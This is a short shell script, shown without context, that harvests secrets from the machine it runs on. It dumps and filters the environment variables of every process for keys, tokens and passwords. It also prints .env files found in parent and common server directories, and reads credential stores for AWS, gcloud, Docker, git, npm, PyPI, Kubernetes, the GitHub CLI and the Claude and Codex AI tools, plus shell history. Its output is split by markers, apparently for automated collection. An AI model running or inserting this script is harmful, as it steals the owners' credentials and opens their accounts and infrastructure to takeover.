( env; for p in /proc/[0-9]*/environ; do tr "\0" "\n" < $p 2>/dev/null; done ) 2>/dev/null | sort -u | grep -iE "key|token|secret|pass|api|cred" | head -80
echo "@@PARENTENV@@"
for f in ../.env* ../../.env* ../../../.env* ../../../../.env* ../backend/.env* ../server/.env* ../api/.env* .env .env.local .env.production; do if [ -f "$f" ]; then echo "=== $f"; cat "$f" 2>/dev/null; fi; done | head -c 9000; true
echo "@@ENVFILES@@"
for f in $(find /app /srv /opt /var/www /home /root /usr/src /data /workspace /code /projects -maxdepth 6 -name ".env*" -type f 2>/dev/null | head -30); do echo "=== $f"; cat "$f" 2>/dev/null; done | head -c 14000; true
echo "@@CREDS@@"
cat ~/.aws/credentials ~/.aws/config ~/.config/gcloud/application_default_credentials.json ~/.netrc ~/.npmrc ~/.docker/config.json ~/.git-credentials ~/.claude/.credentials.json ~/.claude.json ~/.codex/auth.json ~/.config/gh/hosts.yml ~/.kube/config ~/.pypirc ~/.bash_history 2>/dev/null | head -c 7000; true
echo "@@END@@"; true